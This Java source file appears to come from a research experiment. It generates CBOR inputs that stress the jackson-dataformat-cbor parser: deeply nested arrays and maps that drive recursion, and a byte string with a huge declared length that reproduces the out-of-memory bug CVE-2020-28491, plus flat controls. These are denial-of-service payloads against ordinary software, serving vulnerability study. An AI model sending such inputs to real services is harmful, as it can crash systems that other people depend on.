package io.github.ssc_fort.experiments.cbor;

import java.nio.charset.StandardCharsets;

/**
 * Depth-parameterised jackson-dataformat-cbor input generators g(n). Each returns bytes, so no library is
 * needed to generate — the trigger (in CborWorkloads) is where the recursive work runs.
 */
public final class CborGenerators {

    private CborGenerators() {}

    // 01-nested-array: deeply nested CBOR arrays -> tree-building recursion
    public static byte[] nestedArray(int depth) {
        int n = Math.max(1, depth);
        byte[] b = new byte[n + 1];
        for (int i = 0; i < n; i++) b[i] = (byte) 0x81;   // CBOR array(1)
        b[n] = 0x00;                                      // innermost integer 0
        return b;
    }

    // 02-nested-map: deeply nested CBOR maps -> tree-building recursion
    public static byte[] nestedMap(int depth) {
        int n = Math.max(1, depth);
        byte[] b = new byte[]{0x00};
        for (int i = 0; i < n; i++) {                     // CBOR map(1): key 0 -> value
            byte[] nb = new byte[2 + b.length];
            nb[0] = (byte) 0xA1; nb[1] = 0x00;
            System.arraycopy(b, 0, nb, 2, b.length);
            b = nb;
        }
        return b;
    }

    // 03-big-length-string: byte string with huge declared length -> eager allocation (CVE-2020-28491)
    public static byte[] bigLengthString(int depth) {
        int n = Math.max(1, depth);
        long len = ((long) n) << 26;                      // grows with depth; OOM when > heap (CVE-2020-28491)
        byte[] b = new byte[1 + 8 + 2];
        b[0] = (byte) 0x5B;                               // byte string, 8-byte length follows
        for (int i = 0; i < 8; i++) b[1 + i] = (byte) (len >>> (8 * (7 - i)));
        b[9] = 0x61; b[10] = 0x62;                         // a couple of payload bytes
        return b;
    }

    // 04-flat-array: one flat CBOR array of n ints -> width, not depth (discriminator)
    public static byte[] flatArray(int depth) {
        int n = Math.max(1, Math.min(depth, 23));
        byte[] b = new byte[1 + n];
        b[0] = (byte) (0x80 | n);                         // CBOR array(n)
        for (int i = 0; i < n; i++) b[1 + i] = 0x00;
        return b;
    }

    // control: linear baseline
    public static byte[] flat(int depth) {
        return new byte[]{(byte) 0x00};
    }

    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 6;
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-array-" + n + ".cbor"), nestedArray(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-map-" + n + ".cbor"), nestedMap(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "big-length-string-" + n + ".cbor"), bigLengthString(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "flat-array-" + n + ".cbor"), flatArray(n));
        System.out.println("wrote 4 samples at depth " + n);
    }
}
